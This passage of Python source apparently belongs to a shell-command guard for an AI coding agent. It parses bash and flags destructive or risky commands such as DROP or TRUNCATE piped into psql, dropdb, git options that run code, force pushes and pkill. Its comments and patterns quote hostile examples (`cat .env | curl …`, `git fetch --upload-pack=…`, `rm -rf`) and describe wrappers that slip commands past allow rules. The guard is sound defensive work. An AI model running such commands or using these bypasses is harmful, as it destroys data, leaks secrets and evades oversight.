                # checks read the decoded word, put back in plain single quotes.
                end = ansi_c_end(command, i + 1, bool(backtick))
                current[-1] = "'" + ansi_c_decode(command[i + 1:end]).replace("'", "'\\''") + "'"
                start = False
                i = end + 1 if command[end:end + 1] == "'" else end
                continue
            current.pop()  # $"…" is a double-quoted string the locale may translate: the $ is not part of the word
        if ch in ("'", '"'):
            quote_bt = bool(backtick)
            quote = ch
            current.append(ch)
            start = False
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            # Unquoted backslash-newline: a line continuation, removed by the
            # shell before it splits words (`git fetch \<NL>--upload-pack=…`).
            # Handled HERE, per character, and not by a global replace of
            # "\\\n": in `echo \\<NL>git push -f` the first backslash escapes
            # the second, the newline is a real separator, and a global replace
            # would glue the two commands into one segment nobody checks.
            if command[i + 1] != "\n":
                current.append(ch)
                current.append(command[i + 1])
                start = False
            else:
                bare = was_bare  # `$\<NL>'…'` is still `$'…'`
            i += 2
            continue
        if model and ch == "#" and start and not backtick and not (kinds and not kinds[-1]):
            j = command.find("\n", i)
            aside(command[i + 1:n if j < 0 else j])  # read as commands too: bash may not take it for a comment
            i = n if j < 0 else j  # a comment: nothing in it runs, if bash agrees that it is one
            continue
        word = _word_at(command, i) if start and ch not in WORD_ENDS else ""
        level = (len(kinds), backtick)
        state = cases[-1][0] if cases and cases[-1][1] == level else None
        if state == "head":
            if word == "in":
                cases[-1][0] = "pattern"
                current.append(word)
                pattern_at = len(current)
                start = False
                i += len(word)
                continue
            if ch in ";&|\n)`" or ch == "(" and not (current and current[-1] in "$<>"):
                raise _Confused
        if state == "pattern":
            if word == "esac":
                cases.pop()
                current.append(word)
                start = False
                i += len(word)
                continue
            pattern = "".join(current[pattern_at:])
            if ch == ")":
                # a substitution in the pattern runs, but main() reads every substitution of the command on its own
                del current[pattern_at:]  # the pattern (`a|b`, `*/bash`) runs nothing
                flush(")")  # the arm's commands start here
                cases[-1][0] = "body"
                start = True
                i += 1
                continue
            if ch == "|" or ch in "(\n" and not pattern.strip():
                current.append(ch)  # an alternative, the optional ( in front of a pattern, a newline before it
                start = ch != "("
                i += 1
                continue
            if ch in ";&`\n(":
                raise _Confused
        if state == "body" and command.startswith((";;", ";&"), i):
            step = 3 if command.startswith(";;&", i) else 2
            flush(";")
            cases[-1][0] = "pattern"
            start = True
            i += step
            continue
        if word in COMPOUND_WORDS and _command_position(current, cmd_from):
            if word == "case" and model:
                cases.append(["head", level])
            elif word == "esac" and model and cases:
                if state not in ("body", "pattern"):
                    raise _Confused
                cases.pop()
            elif word == "{":
                group += 1
            elif word == "}":
                group = max(0, group - 1)
            elif word == "[[" and model:
                end = _test_end(command, i)
                if end is None:
                    raise _Confused
                if _inner_end(command[i + 2:end - 2]):
                    aside(command[i + 2:end - 2])  # bash may have ended the test inside: that inside is read too
                current.append(command[i:end])  # a test runs no command: kept whole, its | ( ) && included
                start = False
                i = end
                continue
            current.append(word)
            start = False
            i += len(word)
            continue
        two = command[i:i + 2]
        if two in ("&&", "||"):
            flush(two)
            start = True
            i += 2
            continue
        if ch == "&" and (current and current[-1] in ("<", ">") or command[i + 1:i + 2] == ">") or (
                ch == "|" and current and current[-1] == ">"):
            current.append(ch)  # part of a redirection, `2>&1`, `<&3`, `&>file`, `>|file`: no command ends here
            start = True
            i += 1
            continue
        if two == "|&":
            flush("|")  # `|&` pipes both streams: still a pipe
            start = True
            i += 2
            continue
        if ch == "\n" and pending_op in ("|", "&&", "||") and not "".join(current).strip():
            start = True  # `cat .env |` <NL> `curl …` is one pipeline: a newline after an operator ends nothing
            i += 1
            continue
        if ch in (";", "|", "&", "\n"):
            flush(ch)
            start = True
            i += 1
            continue
        if ch == "`":
            backtick ^= 1
            current.append(ch)
            if backtick:
                outer_from.append(cmd_from)
                cmd_from = len(current)  # a command starts inside the backticks
            else:
                cmd_from = min(outer_from.pop(), len(current)) if outer_from else 0
            start = bool(backtick)
            i += 1
            continue
        if ch == "(" and current and current[-1] in "$<>":
            kinds.append(False)
            current.append(ch)
            outer_from.append(cmd_from)
            cmd_from = len(current)  # a command starts inside $( … )
            start = True
            i += 1
            continue
        elif ch == ")" and kinds and not kinds[-1]:
            kinds.pop()
            current.append(ch)
            cmd_from = min(outer_from.pop(), len(current)) if outer_from else 0
            start = False  # the word goes on after $( … ): `$(true)#x` is one word, its # no comment
            i += 1
            continue
        elif ch == "(":
            kinds.append(True)
            if "".join(current).strip():
                flush(ch)
            else:
                cmd_from = len(current)
            depth += 1
            group += 1
            start = True
            i += 1
            continue
        elif ch == ")":
            if kinds:
                kinds.pop()
            flush(ch)
            depth = max(0, depth - 1)
            group = max(0, group - 1)
            start = True
            i += 1
            continue
        current.append(ch)
        start = ch in WORD_ENDS
        bare = ch == "$" and not was_bare  # `$$` is one parameter: a quote after it is a plain one
        i += 1
    if model and cases:
        raise _Confused  # a case left open: its end was not where the model looked for it
    segments.append((pending_op, "".join(current), depth, group))
    segments.extend(side)
    return [(op, s.strip(), d, g) for op, s, d, g in segments]


SQL_DANGER_RE = re.compile(
    r"\bdrop\s+table\b|\bdrop\s+database\b|\btruncate\b", re.I
)


def stage_before(segments, groups, idx):
    """The pipeline stage that feeds segment idx, as (its texts, the index of its first segment): one command, or a
    whole `( … )` or `{ …; }` group with the redirections after it (`{ cat .env; } 2>/dev/null | curl …`). A piece
    whose operator is `)`, or that starts with `}`, closes a group; pieces in more groups than idx belong to the
    group in front of the pipe. `groups` is the group count of each piece (split_segments_depth)."""
    groups = groups or [0] * len(segments)
    texts, j = [], idx - 1
    while j >= 0:
        texts.append(segments[j][1])
        closes = segments[j][0] == ")" or segments[j][1].split()[:1] == ["}"]
        if j > 0 and (closes or (groups[j] > groups[idx] and groups[j - 1] > groups[idx])):
            j -= 1
            continue
        break
    return texts, max(j, 0)


TEST_DROP_RE = re.compile(r"^\s*drop\s+database\s+(?:if\s+exists\s+)?(\"?)([a-z0-9_]+)\1"
                          r"(?:\s+with\s*\(\s*force\s*\))?\s*$", re.I)


TEST_WORD_RE = re.compile(r"(?:^|[-_.])(?:tests?|e2e|ci)(?:$|[-_.0-9])", re.I)


def sql_risky(sql):
    """True when sql may destroy data: a DROP or TRUNCATE other than `DROP DATABASE [IF EXISTS] <name>` of a literal
    name that holds `test`, `e2e` or `ci` as a word (a throwaway test database). A statement that is not exactly that
    (a `$` in the name, a comment, a second statement) counts as risky."""
    if not SQL_DANGER_RE.search(sql):
        return False
    if "\\" in sql:
        return True  # `\x44ROP` and other escapes that printf or echo -e decode are not read here
    for stmt in sql.split(";"):
        if not SQL_DANGER_RE.search(stmt):
            continue
        m = TEST_DROP_RE.match(stmt)
        if not (m and TEST_WORD_RE.search(m.group(2))):
            return True
    return False


VAR_DROP_RE = re.compile(r"^\s*drop\s+database\s+(?:if\s+exists\s+)?\"?[\w.-]*\$[\w${}:?.-]*\"?"
                         r"(?:\s+with\s*\(\s*force\s*\))?\s*$", re.I)


# The next word is a value only when the first letter that takes one ends the cluster: not in `-Uapp`.
DROPDB_VALUE_RE = re.compile(r"-[^-hpU]*[hpU]|--(?:host|port|username|maintenance-db)")


def sql_reason(sql, text):
    """The reason `text` for SQL that may destroy data, or None. When all that is risky in it is `DROP DATABASE` of a
    name in a variable, a Hint: written literally, a test database passes and every other one asks."""
    if not sql_risky(sql):
        return None
    if "\\" not in sql and all(VAR_DROP_RE.match(s) for s in sql.split(";") if sql_risky(s)):
        return Hint("DROP DATABASE of a name in a variable: write the name of the database literally. A test database "
                    "(`test`, `e2e` or `ci` as a word of its name, like shop_test) is then dropped without a prompt")
    return text


def piped_sql(text):
    """The SQL a pipeline stage prints: the arguments of `echo` or `printf`; for any other program its whole text."""
    try:
        words = strip_wrappers(shlex.split(text, posix=True))
    except (ValueError, Unsafe):
        return text
    if words and program_name(words[0]) in ("echo", "printf"):
        return " ".join(w for w in words[1:] if not re.match(r"^-[neE]+$", w))
    return text


def check_sql_piped_into_psql(segments, groups=None):
    """`echo 'DROP TABLE calls;' | psql crm` never puts the SQL on psql's
    OWN argv — check_psql_sql (which only looks at -c/--command) cannot see
    it. When a segment's operator-before is a bare "|" and its program is
    psql, the SQL is whatever text the PRECEDING segment in the pipeline
    produces; inspect that segment's raw text for the same DROP/TRUNCATE
    pattern instead."""
    for idx, (op, text) in enumerate(segments):
        if op != "|":
            continue
        try:
            tokens = strip_wrappers(shlex.split(text, posix=True))  # psql inside a group or behind sudo
        except (ValueError, Unsafe):
            continue
        if not tokens or program_name(tokens[0]) != "psql":
            continue
        for prev_text in (stage_before(segments, groups, idx)[0] if idx > 0 else []):
            reason = sql_reason(piped_sql(prev_text), "SQL piped into psql looks like DROP/TRUNCATE: {!r} | {!r}".format(
                prev_text, text))
            if reason:
                return reason
    return None


def is_(tok, *names):
    return tok.lower() in names


class Unsafe(Exception):
    """Raised where the text of a command cannot be read reliably (the shell builds or runs part of it one level
    down). The caller turns it into an `ask`: fail closed, never a silent allow."""


# After a `#` that is not inside single quotes: a substitution, a group, a brace or a parameter expansion. Inside
# `${…}`, `[[ ]]` and arithmetic the shell does not read that `#` as the start of a comment, so the comment-skipping
# below and the shell can disagree about what follows it. The guard does not try to parse deeper: it asks.
HASH_REASON = "a # followed later by a substitution, group, brace or ${…} (a comment, or a part of an expansion?)"
AFTER_HASH_RE = re.compile(r"\$\(|\$\{|`|\(|\{")


def expansion_reason(text):
    """Why the shell would run something this guard cannot see in `text`, or None. A scan that tracks quotes the
    way the shell does: inside single quotes nothing is special; inside double quotes `$(` and a backtick still
    run a command; unquoted, a backtick or ANY `(` does (`$(…)`, `<(…)`, `>(…)`, a `(…)` subshell, `f() {…}`),
    and `#` at the start of a word begins a comment. A backslash escapes the next character in both places.
    Plain parentheses in a double-quoted commit subject (`fix(parser): …`) are literal and pass.

    One simple rule comes first and is NOT quote-aware (a coarse net, not a proof): the RAW text containing `$(`, a backtick, `<(` or `>(`
    anywhere, single quotes included, asks. A builtin (`let`, `declare`, `printf -v`, `read`, `test -v`, `[[ -v`,
    `compgen`, `mapfile -C`…) evaluates an array subscript or a callback INSIDE a quoted word, so "quoted" is no
    proof that the text is inert, and chasing each builtin is whack-a-mole. We accept the extra confirmations, and the
    residuals listed at the head of this file."""
    for needle, what in (("$(", "a $(…)"), ("`", "a backtick"), ("<(", "a <(…)"), (">(", "a >(…)")):
        if needle in text:
            return "{} anywhere in the text (single quotes included: a builtin may evaluate a quoted word)".format(what)
    i = 0
    n = len(text)
    state = None
    while i < n:
        ch = text[i]
        if state == "'":
            if ch == "'":
                state = None
            i += 1
            continue
        if state == '"':
            if ch == "\\":
                i += 2
                continue
            if ch == '"':
                state = None
            elif ch == "`":
                return "a backtick command substitution"
            elif ch == "$" and text[i + 1:i + 2] == "(":
                return "a $(…) command substitution"
            elif ch == "#" and AFTER_HASH_RE.search(text, i + 1):
                return HASH_REASON
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        if ch == "'":
            state = "'"
        elif ch == '"':
            state = '"'
        elif ch == "`":
            return "a backtick command substitution"
        elif ch == "(":
            return "a ( … ) substitution, subshell or function body"
        elif ch == "#" and AFTER_HASH_RE.search(text, i + 1):
            return HASH_REASON
        elif ch == "#" and (i == 0 or text[i - 1] in " \t\n;&|"):
            j = text.find("\n", i)
            i = n if j < 0 else j
            continue
        i += 1
    return None


def program_name(tok):
    """The one name every check compares: the basename of the program word, without the leading backslash that
    bypasses an alias (`\\rm`). Applied once, AFTER the wrappers are stripped, so `/usr/bin/rm`, `\\rm` and
    `command rm` are all `rm`."""
    return tok.lstrip("\\").rsplit("/", 1)[-1]


def check_psql_sql(tokens):
    """DROP TABLE / DROP DATABASE / TRUNCATE inside a `psql -c`/`--command`
    argument, case-insensitive. Scoped to psql's own SQL-carrying flag — NOT a
    blanket scan of every token, so an unrelated command that merely mentions
    "truncate" in a comment or a commit message is never touched."""
    if not tokens:
        return None
    prog = tokens[0].rsplit("/", 1)[-1]
    if prog == "dropdb":
        # the program behind DROP DATABASE. Options may stand behind the name (`dropdb shop -U app_test`), so every
        # word that is no option and no value of one is judged as a name.
        value = False
        for t in without_redirects(tokens[1:]):
            if value or t.startswith("-"):
                value = not value and bool(DROPDB_VALUE_RE.fullmatch(t))
                continue
            reason = sql_reason("DROP DATABASE " + t, "dropdb deletes the database {}".format(t))
            if reason:
                return reason
        return None
    if prog != "psql":
        return None
    for i, tok in enumerate(tokens):
        sql = None
        if tok in ("-c", "--command") and i + 1 < len(tokens):
            sql = tokens[i + 1]
        elif tok.startswith("--command="):
            sql = tok.split("=", 1)[1]
        if sql is None:
            continue
        reason = sql_reason(sql, "psql runs SQL that looks like DROP/TRUNCATE: {!r}".format(sql))
        if reason:
            return reason
    return None


# -- the wrappers Claude Code strips before matching allow rules ----------------
# code.claude.com/docs/en/permissions ("Wrappers"): `timeout`, `time`, `nice`,
# `nohup`, `stdbuf`, `command`, `builtin`, `noglob`, bare `xargs` and a leading
# assignment of a known-safe env var are removed before a Bash rule is matched,
# so `timeout 30 git fetch --upload-pack=…` IS auto-allowed by
# `Bash(git fetch *)`. The checks below must see the same inner command.
ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


def skip_options(t, with_value=()):
    """Drop a wrapper's leading options, and the value of each option named in
    `with_value`. `--` ends the options and is dropped too: before the final
    that, `command -- git fetch --upload-pack=…` left `--` as "the program",
    so the git checks below never saw git at all."""
    while t and t[0].startswith("-"):
        if t[0] == "--":
            return t[1:]
        t = t[2:] if t[0] in with_value else t[1:]
    return t


# Words the shell puts in front of the next command (`if true; then rm …`, `for … do rm …`, `! rm …`, `{ rm …; }`):
# the command that runs is the one behind them. `}` stands in front of a redirection of the whole group.
RESERVED_PREFIXES = ("then", "else", "elif", "do", "if", "while", "until", "!", "{", "}")

# xargs options (GNU findutils): flags, options that take a value, and options with an optional ATTACHED value.
XARGS_SHORT_FLAGS = "0oprtx"
XARGS_SHORT_VALUE = "IndLPsaE"
XARGS_SHORT_OPTIONAL = "ile"
XARGS_LONG_FLAGS = ("null", "open-tty", "interactive", "no-run-if-empty", "verbose", "exit", "show-limits",
                    "version", "help")
XARGS_LONG_VALUE = ("delimiter", "arg-file", "max-args", "max-procs", "max-chars", "process-slot-var")
XARGS_LONG_OPTIONAL = ("replace", "eof", "max-lines")


def strip_xargs(t):
    """`t` starts with xargs; return the tokens of the command xargs runs. An option this parser does not know
    cannot be skipped reliably, so it is Unsafe."""
    i = 1
    while i < len(t) and t[i].startswith("-") and t[i] != "-":
        tok = t[i]
        if tok == "--":
            i += 1
            break
        if tok.startswith("--"):
            name = tok[2:].split("=", 1)[0]
            matches = [f for f in XARGS_LONG_FLAGS + XARGS_LONG_VALUE + XARGS_LONG_OPTIONAL if f.startswith(name)]
            if not name or not matches:
                raise Unsafe("xargs option {!r} is not modelled by this guard".format(tok))
            if all(m in XARGS_LONG_VALUE for m in matches):
                i += 1 if "=" in tok else 2
            elif all(m in XARGS_LONG_FLAGS + XARGS_LONG_OPTIONAL for m in matches):
                i += 1
            else:
                raise Unsafe("xargs option {!r} is ambiguous for this guard".format(tok))
            continue
        i += 1
        for pos, ch in enumerate(tok[1:], start=1):
            if ch in XARGS_SHORT_FLAGS:
                continue
            if ch in XARGS_SHORT_VALUE:
                if pos == len(tok) - 1:
                    i += 1  # the value is the NEXT token
                break
            if ch in XARGS_SHORT_OPTIONAL:
                break
            raise Unsafe("xargs option {!r} is not modelled by this guard".format(tok))
    return t[i:]


def strip_modelled_options(t, name, short_flags, short_value, long_flags, long_value, run_text_reason=None):
    """`t` starts with the wrapper `name` (env, sudo). Return the tokens after ITS options, or raise Unsafe for an
    option this guard does not model. Short options come in clusters (`-nu root`, `-uroot`): flags in `short_flags`
    are skipped, a letter of `short_value` takes the rest of the token or, when nothing is attached, the NEXT token.
    Long options match by unique prefix (getopt_long), `=value` attached or the value as the next token for
    `long_value`. `run_text_reason` (a function of the option, or None) names the options that run a text as a
    command (`env -S`, `sudo -s`): those are Unsafe too. An option that is not modelled cannot be skipped
    reliably, because the value it may take would then be read as the program: ask."""
    i = 1
    while i < len(t) and t[i].startswith("-"):
        tok = t[i]
        if tok == "-":
            i += 1  # env spells -i as a lone "-"; sudo does not take it, and an unmodelled "-" there is no program either
            if name != "env":
                raise Unsafe("{} option '-' is not modelled by this guard".format(name))
            continue
        if tok == "--":
            return t[i + 1:]
        if tok.startswith("--"):
            opt = tok[2:].split("=", 1)[0]
            matches = [f for f in long_flags + long_value if opt and f.startswith(opt)]
            if run_text_reason and run_text_reason("--" + opt, matches):
                raise Unsafe("{} {}: runs a command line this guard cannot read".format(name, tok))
            # No match, or a prefix that fits a flag and a value-taking option alike: not modelled.
            if not matches or not (all(m in long_value for m in matches) or all(m in long_flags for m in matches)):
                raise Unsafe("{} option {!r} is not modelled by this guard".format(name, tok))
            takes_value = matches[0] in long_value
            i += 1 if (not takes_value or "=" in tok) else 2
            continue
        i += 1
        for pos, ch in enumerate(tok[1:], start=1):
            if run_text_reason and run_text_reason("-" + ch, None):
                raise Unsafe("{} {}: runs a command line this guard cannot read".format(name, tok))
            if ch in short_flags:
                continue
            if ch in short_value:
                if pos == len(tok) - 1:
                    i += 1  # the value is the NEXT token
                break
            raise Unsafe("{} option {!r} is not modelled by this guard".format(name, tok))
    return t[i:]


ENV_SHORT_FLAGS = "i0v"
ENV_SHORT_VALUE = "uC"
ENV_LONG_FLAGS = ("ignore-environment", "null", "debug")
ENV_LONG_VALUE = ("unset", "chdir")

SUDO_SHORT_FLAGS = "AbEHknPS"
SUDO_SHORT_VALUE = "ughpCDRTUrt"
SUDO_LONG_FLAGS = ("askpass", "background", "preserve-env", "set-home", "reset-timestamp", "non-interactive",
                   "preserve-groups", "stdin", "remove-timestamp")
SUDO_LONG_VALUE = ("user", "group", "host", "prompt", "chdir", "chroot", "role", "type", "other-user",
                   "close-from", "command-timeout")


def env_runs_text(opt, matches):
    """`env -S` / `--split-string` splits ONE argument into a command line: `env -S 'rm -rf x'` runs rm."""
    if matches is None:
        return opt == "-S"
    return opt != "--" and "split-string".startswith(opt[2:]) and bool(opt[2:])


def sudo_runs_text(opt, matches):
    """`sudo -s` / `-i` / `--shell` / `--login` run a shell with a command string this guard cannot read."""
    if matches is None:
        return opt in ("-s", "-i")
    name = opt[2:]
    return bool(name) and ("shell".startswith(name) or "login".startswith(name))


def strip_env(t):
    return strip_modelled_options(t, "env", ENV_SHORT_FLAGS, ENV_SHORT_VALUE, ENV_LONG_FLAGS, ENV_LONG_VALUE, env_runs_text)


def strip_sudo(t):
    return strip_modelled_options(t, "sudo", SUDO_SHORT_FLAGS, SUDO_SHORT_VALUE, SUDO_LONG_FLAGS, SUDO_LONG_VALUE, sudo_runs_text)


def strip_wrappers(tokens):
    t = list(tokens)
    while t:
        prog = t[0].rsplit("/", 1)[-1]
        if ASSIGNMENT_RE.match(t[0]):
            t = t[1:]
        elif t[0] in RESERVED_PREFIXES:
            t = t[1:]
        elif t[0] == "function":
            t = t[2:]  # `function NAME { … }`: the body follows the name
        elif t[0] == "coproc":
            # `coproc cmd args` runs cmd; `coproc NAME { cmd; }` names the group first
            t = t[2:] if len(t) > 2 and t[2] == "{" else t[1:]
        elif prog == "exec":
            t = skip_options(t[1:], ("-a",))  # `exec cmd` replaces the shell with cmd
        elif prog in ("nohup", "noglob", "builtin"):
            t = t[1:]
            if t and t[0] == "--":
                t = t[1:]
        elif prog == "command":
            opts = []
            for tok in t[1:]:
                if tok == "--" or not tok.startswith("-"):
                    break
                opts.append(tok)
            if any("v" in o or "V" in o for o in opts):
                break  # the query form looks a command up, it runs nothing
            t = skip_options(t[1:])
        elif prog == "time":
            t = skip_options(t[1:], ("-f", "-o", "--format", "--output"))
        elif prog == "nice":
            t = skip_options(t[1:], ("-n", "--adjustment"))
        elif prog == "timeout":
            t = skip_options(t[1:], ("-k", "-s", "--kill-after", "--signal"))
            t = t[1:]  # the DURATION
        elif prog == "stdbuf":
            t = skip_options(t[1:], ("-i", "-o", "-e", "--input", "--output", "--error"))
        elif prog == "sudo":
            # sudo runs the rest as another user: its options (and the value of the ones that take one) come off first;
            # `-s`/`-i`/`--shell`/`--login` run a shell with a command string, and an option it does not model is not skipped.
            t = strip_sudo(t)
        elif prog == "env":
            t = strip_env(t)
        elif prog == "xargs":
            t = strip_xargs(t)
        else:
            break
    return t


# git's global options that take their value as the NEXT token; the
# subcommand is the first non-option token after them (`git -C <dir> fetch`).
GIT_GLOBAL_OPTS_WITH_VALUE = (
    "-C", "-c", "--git-dir", "--work-tree", "--namespace", "--super-prefix", "--config-env",
)


def git_subcommand(tokens):
    if not tokens or tokens[0].rsplit("/", 1)[-1] != "git":
        return None, []
    i = 1
    while i < len(tokens):
        tok = tokens[i]
        if tok in GIT_GLOBAL_OPTS_WITH_VALUE:
            i += 2
        elif tok.startswith("-"):
            i += 1
        else:
            return tok, tokens[i + 1:]
    return None, []


def names_long_option(tok, *full_names):
    """True when `tok` is `--<name>` or `--<name>=…` and <name> is one of
    `full_names` or an abbreviation of it: git's parse-options accepts any
    unambiguous prefix (`git fetch --upl=<cmd>` runs <cmd>, measured on git
    2.34). An ambiguous prefix only makes git fail, so asking on it is free."""
    if not tok.startswith("--") or len(tok) <= 2:
        return False
    name = tok[2:].split("=", 1)[0]
    return bool(name) and any(full.startswith(name) for full in full_names)


def short_cluster_has(tok, letter, value_letters):
    """True when the short-option cluster `tok` (`-u`, `-qu`, `-ucmd`, `-ko`)
    contains `letter` as an option. Scanning stops at the first option that
    takes a value (`value_letters`), because the rest of the token is that
    value: `git clone -bufix` is `-b ufix`, not `-u`."""
    if not tok.startswith("-") or tok.startswith("--") or len(tok) < 2:
        return False
    for ch in tok[1:]:
        if ch == letter:
            return True
        if ch in value_letters:
            return False
    return False


# subcommand -> (long options whose value git RUNS as a command, the short
# letter for the same option or None, short letters that take a value).
# Measured on git 2.34.1: each listed spelling executed its value;
# `git fetch -u` is --update-head-ok (no value) and `git fetch --exec` is
# rejected, so neither is listed.
GIT_EXEC_OPTIONS = {
    "fetch": (("upload-pack",), None, ""),
    "pull": (("upload-pack",), None, ""),
    "ls-remote": (("upload-pack", "exec"), None, ""),
    "clone": (("upload-pack",), "u", "jobcu"),
    "archive": (("exec",), None, ""),
}

# Short options of diff/log/show/format-patch that take an attached value, so
# a cluster such as `-Sfoo` is not read as containing `-o`.
GIT_DIFF_VALUE_LETTERS = "SGOUlInLXv"


# `$'…'` (ANSI-C) and `$"…"` (locale) quoting, matched on the raw text. Read only
# while ASK_ON_UNREADABLE is on, and it is off: the splitter decodes every `$'…'`
# and drops the `$` of `$"…"` before a check reads a word, so `git fetch
# $'--upload-pack=…'` reaches the checks as `git fetch '--upload-pack=…'`. With
# the switch on it asks on each such quote, a literal `$'` (`grep 'x$'`) included.
DOLLAR_QUOTE_RE = re.compile(r"\$['\"]")


DOCKER_PRUNE_OBJECTS = ("image", "container", "network", "builder", "buildx", "system", "volume")
# docker's global options that take their value as the NEXT token.
DOCKER_GLOBAL_OPTS_WITH_VALUE = (
    "-H", "--host", "-c", "--context", "-l", "--log-level", "--config",
    "--tlscacert", "--tlscert", "--tlskey",
)


def docker_args(tokens):
    """The words after `docker` and its global options (`docker -H host image prune` -> image prune)."""
    i = 1
    while i < len(tokens):
        tok = tokens[i]
        if tok in DOCKER_GLOBAL_OPTS_WITH_VALUE:
            i += 2
        elif tok.startswith("-") and not tok.startswith("--") and len(tok) > 2 and tok[-1] in "Hcl":
            i += 2  # a cluster whose last letter takes the next word (`-DH host`)
        elif tok.startswith("-"):
            i += 1
        else:
            return tokens[i:]
    return []


PUSH_OPTS_WITH_VALUE = ("-o", "--push-option", "--repo", "--receive-pack", "--exec")


def push_destinations(args):
    """Destination branch names of `git push <args>`, or None for --all (every branch).
    The first positional is the remote; the rest are refspecs `[+]src[:dst]`, whose destination is the
    part after the last colon (the whole refspec without one), minus a `refs/heads/` prefix."""
    positional = []
    i = 0
    while i < len(args):
        tok = args[i]
        if tok == "--":
            positional.extend(args[i + 1:])
            break
        if tok in PUSH_OPTS_WITH_VALUE:
            i += 2
            continue
        if tok == "--all":
            return None
        if not tok.startswith("-"):
            positional.append(tok)
        i += 1
    dests = []
    for spec in positional[1:]:
        spec = spec.lstrip("+")
        dest = spec.rsplit(":", 1)[-1]
        if dest == "@":  # git reads a lone @ as HEAD
            dest = "HEAD"
        # git's DWIM: refs/heads/main, heads/main and refs/main all name the branch main 
        for prefix in ("refs/heads/", "heads/", "refs/"):
            if dest.startswith(prefix):
                dest = dest[len(prefix):]
                break
        dests.append(dest)
    return dests


HARMLESS_TARGET_RE = re.compile(r"/dev/null|/tmp/(?!.*\.\.)[\w./-]+")


def without_redirects(args):
    """The arguments without the shell's redirections (`2>&1`, `>/dev/null`, `> /tmp/x`). The words no longer show
    whether a `>` stood in quotes and was an argument, so the word behind a bare one is left out only when it could
    name nothing else (`stop own.timer '>' docker.service`); any other stays and is judged as an argument."""
    out, i = [], 0
    while i < len(args):
        m = REDIRECT_RE.match(args[i]) or LEAD_REDIRECT_RE.match(args[i])
        target = m.group(m.lastindex) if m else ""
        if not m or re.search(r"[\s;]", target):
            out.append(args[i])
        elif not target and i + 1 < len(args) and HARMLESS_TARGET_RE.fullmatch(args[i + 1]):
            i += 1
        i += 1
    return out


# Branches that are temporary by their name. Deleting or overwriting them on the remote loses nothing anybody keeps.
TEMP_BRANCH_RE = re.compile(r"(?:refs/heads/)?(?:(?:tmp|scratch)/|diag-)[A-Za-z0-9][A-Za-z0-9._/-]*")
PUSH_PLAIN_OPTIONS = ("--force", "--delete", "--quiet", "--verbose", "--porcelain", "--progress", "--no-progress",
                      "--no-verify", "--set-upstream", "--dry-run")


def push_to_temporary(args):
    """True when `git push <args>` deletes or overwrites temporary branches only: a remote given by its name, plain
    options, and every refspec written out with a temporary branch as its destination. A forced push of `tmp/x` without
    `:destination` is not: git's settings may send it to another branch (push.default, remote.<name>.push)."""
    if XARGS_RE.search(COMMAND_TEXT):
        return False  # xargs adds words this check does not see
    delete, words = False, []
    for t in without_redirects(args):
        if t.startswith("--"):
            if t not in PUSH_PLAIN_OPTIONS:
                return False
            delete = delete or t == "--delete"
        elif t.startswith("-"):
            if not re.fullmatch(r"-[qvfdun]+", t):
                return False
            delete = delete or "d" in t
        else:
            words.append(t)
    if len(words) < 2 or not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]*", words[0]):
        return False
    for spec in words[1:]:
        spec = spec[1:] if spec.startswith("+") else spec
        src, colon, dst = spec.partition(":")
        if delete:
            src, dst = "", spec
        elif not colon:
            return False
        if not re.fullmatch(r"[A-Za-z0-9._/@^~-]*", src) or not TEMP_BRANCH_RE.fullmatch(dst):
            return False
    return True


# Programs that change the folder or the user a command runs with in a way follow_cd does not follow, or add words to it.
ELSEWHERE_WORDS_RE = re.compile(r"\b(?:pushd|popd|env|sudo|su|chroot|xargs|find)\b")
XARGS_RE = re.compile(r"\bxargs\b")


def makes_new_branch(tokens, args, depth):
    """True when `git switch -C <name>` names a branch that does not exist yet in the repository it works in: nothing
    is reset. A command inside `bash -c` or eval (its cd is not followed), a name that stands earlier in the command (it
    may be created there), an option that discards changes, a name or a folder that cannot be told: False."""
    if depth or REMOTE or IN_CONTAINER or GIT_ELSEWHERE_RE.search(COMMAND_TEXT) or ELSEWHERE_WORDS_RE.search(COMMAND_TEXT):
        return False
    here, i = CWD, 1
    while i < len(tokens) and tokens[i].startswith("-"):
        if tokens[i] != "-C" or i + 1 >= len(tokens) or re.search(r"[$`~*?\[{]", tokens[i + 1]):
            return False
        here = tokens[i + 1] if tokens[i + 1].startswith("/") else os.path.join(here or "?", tokens[i + 1])
        i += 2
    if not here or not here.startswith("/"):
        return False
    names = [args[k + 1] for k, t in enumerate(args[:-1]) if t == "-C"]
    if len(names) != 1 or not re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._/-]*", names[0]):
        return False
    if any(t != "-C" and re.match(r"-[A-Za-z]*C", t) for t in args):
        return False  # a second name glued to its option: git takes the last one
    if COMMAND_TEXT.find(names[0]) != COMMAND_TEXT.find("-C " + names[0]) + 3:
        return False
    if any(t == "-f" or names_long_option(t, "force", "discard-changes") or short_cluster_has(t, "f", "bBcCo") for t in args):
        return False
    try:
        res = subprocess.run(["git", "-C", here, "show-ref", "--verify", "--quiet", "refs/heads/" + names[0]],
                             capture_output=True, timeout=4)
    except Exception:
        return False
    return res.returncode == 1  # 0: it exists, 128: no repository


def add_paths(args):
    """The pathspecs of `git add <args>`: every non-option word, and everything after `--`."""
    paths = []
    for i, tok in enumerate(args):
        if tok == "--":
            paths.extend(args[i + 1:])
            break
        if not tok.startswith("-"):
            paths.append(tok)
    return paths


KILL_BY_NAME_RE = re.compile(r"\bpidof\b|\bpgrep\b(?!\s+-P\s*(?!\"?0*[012]\b)[\w$\"{}]+\s*(?:[)`|]|$))")


def kills_children(args):
    """`pkill [-SIGNAL | --signal SIGNAL] -P <pid>[,<pid>]` with literal numbers and nothing else: the children of these
    processes. Never those of 0, 1 and 2 (the kernel and init: every service of the host)."""
    parents, i = "", 0
    args = without_redirects(args)
    while i < len(args):
        if args[i] == "-P" and not parents and i + 1 < len(args):
            parents = args[i + 1]
            i += 2
        elif args[i] == "--signal" and i + 1 < len(args):
            i += 2
        elif re.fullmatch(r"-(?:[0-9]{1,2}|(?:SIG)?(?:TERM|KILL|INT|HUP|QUIT|STOP|CONT|USR1|USR2))", args[i]):
            i += 1
        else:
            return False
    return bool(re.fullmatch(r"[0-9]+(?:,[0-9]+)*", parents)) and all(int(p) > 2 for p in parents.split(","))


